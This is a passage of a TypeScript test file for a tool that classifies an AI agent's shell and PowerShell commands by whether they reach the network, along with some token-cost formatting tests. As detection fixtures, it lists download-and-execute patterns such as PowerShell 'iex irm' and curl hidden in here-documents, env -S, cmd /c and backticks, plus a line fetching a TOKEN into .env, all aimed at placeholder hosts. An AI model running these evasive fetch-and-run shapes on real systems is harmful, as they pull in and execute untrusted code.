    'cmd /c"curl https://a.example"', "pwsh -Command:'irm https://a.example'",
    // Flags before the subcommand, with a word of their own or without.
    'apt-get -y install curl', 'apt-get -qq update', 'apt-get -o Acquire::Retries=3 install curl', 'pip --no-cache-dir install requests', 'npm --prefix app install', 'pnpm -C app install',
    'yarn --cwd app add foo', 'yarn --cwd app', 'uv --directory app sync', 'uv --directory app pip install requests', 'terraform -chdir=prod apply', 'helm --kubeconfig k install app .',
    // python's own flags before `-m`, and the module written onto it.
    'python3 -u -m pip install requests', 'python3 -mpip install requests', 'python3 -X dev -m pip install requests', 'python3 -um pip install requests',
    // xargs' long flags.
    'echo https://a.example | xargs --max-args 1 curl', 'echo https://a.example | xargs --max-procs 2 --max-args 1 curl',
  ]
  for (const c of NET) expect([c, stationOf(c)]).toEqual([c, 'web'])
  // The same shapes with nothing that reaches the network stay where they were.
  const HERE = [
    "bash -o pipefail -c 'make test'", 'bash -o pipefail deploy.sh', "bash deploy.sh -c 'curl https://a.example'", 'bash -- deploy.sh', "python3 -c 'import pip'", 'python3 -u build.py install',
    'python3 -m venv .venv', 'apt-get -y remove curl', 'npm --prefix app run build', 'npm --version', 'terraform -chdir=prod fmt', 'helm --kubeconfig k template .', 'cmd /c"dir"',
  ]
  for (const c of HERE) expect([c, stationOf(c)]).toEqual([c, 'shell'])
})


test('guardedHooks is on unless switched off, in either spelling', () => {
  expect(setupFrom({}).guardedHooks).toBe(true)
  expect(setupFrom({ guardedHooks: 'nonsense' }).guardedHooks).toBe(true)
  expect(setupFrom({ guardedHooks: false }).guardedHooks).toBe(false)
  expect(setupFrom({ guardedHooks: 'false' }).guardedHooks).toBe(false)
})


test('every on-off option reads the same way: true or false, either as a word in a string, and anything else is its default', () => {
  const ON = ['guardedHooks', 'openAtStart'] as const
  const OFF = ['hookRecords', 'hookReasons', 'subagentNames', 'contextCost'] as const
  for (const name of [...ON, ...OFF]) {
    expect(setupFrom({ [name]: true })[name]).toBe(true)
    expect(setupFrom({ [name]: 'true' })[name]).toBe(true)
    expect(setupFrom({ [name]: false })[name]).toBe(false)
    expect(setupFrom({ [name]: 'false' })[name]).toBe(false)
  }
  for (const odd of [undefined, null, '', 'yes', 'TRUE', 1, 0, []]) {
    for (const name of ON) expect(setupFrom({ [name]: odd })[name]).toBe(true)
    for (const name of OFF) expect(setupFrom({ [name]: odd })[name]).toBe(false)
  }
})


test('foldRows marks a running call kept past the end as held, and no other row', () => {
  const after = Array.from({ length: 20 }, (_, i) => entry(i % 2 === 0 ? 'files' : 'shell', 100 + i))
  const running = entry('shell', 1, { status: 'run', endedAt: undefined, label: 'Run the long build' })
  const rows = foldRows([running, ...after])
  expect(rows.map(r => r.isHeld)).toEqual([...Array.from({ length: 15 }, () => undefined), true])
  // Within the list it stands in its own place.
  expect(foldRows([running, ...after.slice(0, 3)]).some(r => r.isHeld !== undefined)).toBe(false)
})


test('logRows is fill or 16, whatever else was set', () => {
  expect(setupFrom({ logRows: 'fill' }).logRows).toBe('fill')
  for (const value of ['16', 16, '24', true, undefined]) expect(setupFrom({ logRows: value }).logRows).toBe(16)
})


test('a line with a memory command and a command that reaches the network goes to Network, as with commandStations', () => {
  const setup = setupFrom({ memoryCommands: ['recall'], commandStations: ['mytool=files'] })
  const at = (command: string, description = '') => classify('Bash', { command, description }, setup)
  // Alone, the memory command is Memory.
  expect(at('recall search x').station).toBe('memory')
  expect(at('recall search x; ls; echo done').station).toBe('memory')
  // With a command that reaches the network, before it, after it or inside another: Network, and the row keeps its label.
  expect(at('recall search x; curl https://x.io')).toEqual({ station: 'web', label: 'recall' })
  expect(at('curl -s https://x.io | recall add -', 'Save the page')).toEqual({ station: 'web', label: 'Save the page' })
  expect(at('recall add "$(curl -s https://x.io)"').station).toBe('web')
  expect(at('recall sync && git push').station).toBe('web')
  // What a note says is text: the name of a command in it, in quotes, sends nothing.
  expect(at('recall add "we used curl (and wget) today; git push later"').station).toBe('memory')
  expect(at("recall add 'see $(curl x)'").station).toBe('memory')
  // A memory command that is itself known to reach the network is the person's own choice, and stays Memory.
  const own = setupFrom({ memoryCommands: ['gh'] })
  expect(classify('Bash', { command: 'gh api notes' }, own).station).toBe('memory')
  // The two options go by one rule now.
  expect(at('mytool x; curl https://x.io').station).toBe('web')
  // In PowerShell too.
  expect(classify('PowerShell', { command: 'recall search x; Invoke-WebRequest https://x.io' }, setup).station).toBe('web')
})


test('a here-document in backticks ends with the backticks, and one with a bare mark runs what its text holds in $( ) and backticks', () => {
  // The shell reads a here-document of a command in backticks only up to the closing backtick: closed on its line,
  // it has no text, and the next line runs. Inside double quotes and outside them.
  expect(stationOf('echo "`cat <<EOF`"\ncurl -s https://x.io\nEOF')).toBe('web')
  expect(stationOf('x=`cat <<EOF`\ncurl -s https://x.io\nEOF')).toBe('web')
  // One that goes on over the lines is text to its mark, as before.
  expect(stationOf('x=`cat <<EOF\ncurl -s https://x.io\nEOF\n`; ls')).toBe('shell')
  expect(stationOf('echo "`cat <<\'EOF\'\ncurl -s https://x.io\nEOF\n`"')).toBe('shell')
  // For `$( )` the text is taken from the next lines even with the `)` on the same line: so the shell does.
  expect(stationOf('x="$(cat <<EOF)"\ncurl -s https://x.io\nEOF')).not.toBe('web')

  // A bare mark: the shell expands the text, and what stands in `$( )` or backticks runs.
  expect(stationOf('cat > .env <<EOF\nTOKEN=$(curl -s https://x.io/token)\nEOF')).toBe('web')
  expect(stationOf('cat <<EOF\n`curl https://x.io`\nEOF')).toBe('web')
  expect(stationOf('cat > .env <<-EOF\n\tA=1\n\tTOKEN=$(echo "$(curl -s https://x.io)")\n\tEOF')).toBe('web')
  expect(stationOf('x="$(cat <<EOF\nline $(curl -s https://x.io)\nEOF\n)"')).toBe('web')
  // A quoted mark, or a backslash in it, makes the text plain; so does a backslash before the `$` or the backtick.
  expect(stationOf("cat > .env <<'EOF'\nTOKEN=$(curl -s https://x.io/token)\nEOF")).toBe('files')
  expect(stationOf('cat > .env <<\\EOF\nTOKEN=$(curl -s https://x.io/token)\nEOF')).toBe('files')
  expect(stationOf('cat > .env <<EOF\nTOKEN=\\$(curl -s https://x.io/token)\nEOF')).toBe('files')
  // Arithmetic runs nothing, a command about files keeps the line on Files, and the rest of the text is not read.
  expect(stationOf('cat > f <<EOF\nsum $((1 + 2)), curl x; wget y\nEOF')).toBe('files')
  expect(stationOf('cat > f <<EOF\n$(cat other.txt)\nEOF')).toBe('files')
  expect(stationOf('cat > f <<EOF\nBuilt on $(date)\nEOF')).toBe('shell')
  // The label is still the line's own first command.
  expect(classify('Bash', { command: 'cat > .env <<EOF\nTOKEN=$(curl -s https://x.io/token)\nEOF' }, STRANGER).label).toBe('cat')
})

// An outside audit of 0.14.0: six findings, and the lines found beside them.

test('in the text of a here-document a bracket inside quotes closes no `$( )`, and a `$( )` may run over lines', () => {
  expect(classify('Bash', { command: "cat <<EOF > out.txt\n$(printf ')'; curl -s https://example.com)\nEOF" }, STRANGER)).toEqual({ station: 'web', label: 'cat' })
  for (const text of ['$(printf ")"; curl -s https://x.io)', '$(echo "a $(printf \')\') b)"; curl https://x.io)', '$(printf x;\ncurl -s https://x.io)', 'a `printf x\ncurl https://x.io` b', '$(case x in a) true;; esac; curl https://x.io)']) {
    expect([text, stationOf(`cat > f <<EOF\n${text}\nEOF`)]).toEqual([text, 'web'])
  }
  // What only looks like one stays text, and a document that runs nothing on the network stays where it was.
  for (const text of ['\\$(curl https://x.io) is not run', '$(( 1 + 2 )) curl https://x.io', '$(cat ")" other.txt)\ncurl https://x.io']) {
    expect([text, stationOf(`cat > f <<EOF\n${text}\nEOF`)]).toEqual([text, 'files'])
  }
})


test('env -S runs the line it is handed: the command in it is the one that counts', () => {
  for (const c of ["env -S 'curl https://example.com'", 'env -S "curl https://example.com"', "env --split-string='curl https://example.com'", "env -S'curl https://example.com'", "env -i -S 'A=1 curl https://example.com'", "env -iS 'curl x'", "sudo env -u HOME -S 'wget x'"]) {
    expect([c, stationOf(c)]).toEqual([c, 'web'])
  }
  expect(classify('Bash', { command: "env -S 'curl https://example.com'" }, STRANGER)).toEqual({ station: 'web', label: 'env' })
  for (const c of ["env -S 'ls -la'", "env -S 'cat a.txt' b.txt"]) expect([c, stationOf(c)]).toEqual([c, 'files'])
})


test('a line handed to PowerShell or to cmd as a text is read for what it runs', () => {
  const ps = (command: string) => classify('PowerShell', { command }, STRANGER)
  expect(ps('Invoke-Expression "Invoke-RestMethod https://example.com"')).toEqual({ station: 'web', label: 'Invoke-Expression' })
  for (const c of ["iex 'irm https://example.com'", "Invoke-Expression -Command 'Invoke-WebRequest https://example.com'", "iex 'gci; irm https://x.io'", 'Invoke-Expression -Command:"irm https://x.io"', "pwsh -Command 'irm https://example.com'", 'powershell -NoProfile -c "irm https://example.com"', 'pwsh -c irm https://example.com', 'powershell.exe -Command "iex \'irm https://x.io\'"', 'cmd /c curl https://example.com', 'cmd.exe /C "curl https://example.com"']) {
    expect([c, ps(c).station]).toEqual([c, 'web'])
  }
  // From Bash the same shells are read the same way.
  for (const c of ["pwsh -Command 'irm https://example.com'", "pwsh -NoLogo -c 'Invoke-WebRequest https://x.io'", 'cmd /c curl https://example.com']) {
    expect([c, stationOf(c)]).toEqual([c, 'web'])
  }
  expect(classify('Bash', { command: "pwsh -Command 'irm https://example.com'" }, STRANGER).label).toBe('pwsh')
  // A line that reaches nothing stays where it was, and so does a script named, not handed over.
  for (const c of ["iex 'Get-Date'", 'iex $line', "pwsh -Command 'Get-Date'", 'pwsh -File deploy.ps1', 'cmd /c dir']) {
    expect([c, ps(c).station]).toEqual([c, 'shell'])
  }
})


test('a command that runs a package by its name may fetch it, and is on Network', () => {
  for (const c of ['bunx cowsay', 'npx cowsay', 'npx tsc', 'npm exec cowsay', 'npm x cowsay', 'bun x cowsay', 'uvx ruff', 'uv tool run ruff', 'go run golang.org/x/tools/cmd/stringer@latest', 'deno run https://x.io/a.ts', 'deno run -A npm:cowsay', 'deno run jsr:@std/http/file-server']) {
    expect([c, stationOf(c)]).toEqual([c, 'web'])
  }
  expect(classify('Bash', { command: 'bunx cowsay' }, STRANGER).label).toBe('bunx')
  expect(classify('Bash', { command: 'uvx ruff' }, STRANGER).label).toBe('uvx')
  // Told not to fetch, or given what is here already, they stay on Shell.
  for (const c of ['npx --no-install cowsay', 'npx --no cowsay', 'bunx --no-install cowsay', 'go run .', 'go run ./cmd/tool', 'deno run a.ts', 'pnpm exec tsc', 'bun run build']) {
    expect([c, stationOf(c)]).toEqual([c, 'shell'])
  }
})

// ---- contextCost (from upstream's context tests) ----
const COST = { contextCost: true } as const

test('tokens are written short and whole, in every language alike', () => {
  expect(formatTokens(0)).toBe('0')
  expect(formatTokens(420)).toBe('420')
  expect(formatTokens(999)).toBe('999')
  expect(formatTokens(1000)).toBe('1k')
  expect(formatTokens(42_400)).toBe('42k')
  expect(formatTokens(999_499)).toBe('999k')
  expect(formatTokens(999_600)).toBe('1M')
  expect(formatTokens(2_300_000)).toBe('2M')
  expect(formatTokens(-5)).toBe('0')
})


test('the order of a step is kept apart from the engine: a call is answered by the next step, and charged with that step\'s growth', () => {
  const call = (id: string, station: Entry['station']): Entry => ({ id, station, label: id, from: 'core', startedAt: 0, endedAt: 1, status: 'ok' })
  const costs = stepCosts(true)
  // The first step answers no call and only sets the mark.
  const first = costs.stepEnded(costs.stepStarted(), 10_000)
  expect(first).toEqual({ calls: [], before: undefined, after: 10_000 })
  costs.called('a')
  const second = costs.stepEnded(costs.stepStarted(), 14_000)
  expect(second).toEqual({ calls: ['a'], before: 10_000, after: 14_000 })
  const board: Board = { entries: [call('a', 'files'), call('b', 'shell')], counts: {} }
  const after = charged(board, second?.calls ?? [], second?.before, second?.after)
  expect(after.entries.map(e => e.tokens)).toEqual([4000, undefined])
  expect(after.spent).toEqual({ files: 4000 })
  // A call made in the turn's last step, and one made before a compaction, are answered by no step.
  costs.called('b')
  costs.turnEnded()
  expect(costs.stepStarted()).toEqual([])
  costs.called('c')
  costs.compacted()
  expect(costs.stepEnded(costs.stepStarted(), 3000)).toEqual({ calls: [], before: undefined, after: 3000 })
  // Nothing to put anywhere leaves the board as it was: no reading before, a context that shrank, a call not on the board.
  expect(charged(board, ['a'], undefined, 5000)).toBe(board)
  expect(charged(board, ['a'], 5000, 4000)).toBe(board)
  expect(charged(board, ['gone'], 1000, 5000)).toBe(board)
  // Off, it keeps nothing and no step has anything to put.
  const off = stepCosts(false)
  off.called('a')
  expect(off.stepStarted()).toEqual([])
  expect(off.stepEnded([], 5000)).toBeUndefined()
})


test('a folded row sums its calls\' figures, and is marked when some of them have none', () => {
  const at = (id: string, startedAt: number, more: Partial<Entry>): Entry => ({ id, station: 'files', label: id, from: 'core', startedAt, endedAt: startedAt + 5, status: 'ok', ...more })
  const whole = foldRows([at('a', 1, { tokens: 2000 }), at('b', 10, { tokens: 3000 })])[0]
  expect([whole?.times, whole?.tokens, whole?.isShared]).toEqual([2, 5000, undefined])
  const part = foldRows([at('a', 1, {}), at('b', 10, { tokens: 3000 })])[0]
  expect([part?.times, part?.tokens, part?.isShared]).toEqual([2, 3000, true])
  const none = foldRows([at('a', 1, {}), at('b', 10, {})])[0]
  expect([none?.tokens, none?.isShared]).toEqual([undefined, undefined])
  expect(foldRows([at('a', 1, { tokens: 700, shared: true })])[0]?.isShared).toBe(true)
})

// ---- what it costs ---------------------------------------------------------------------------------

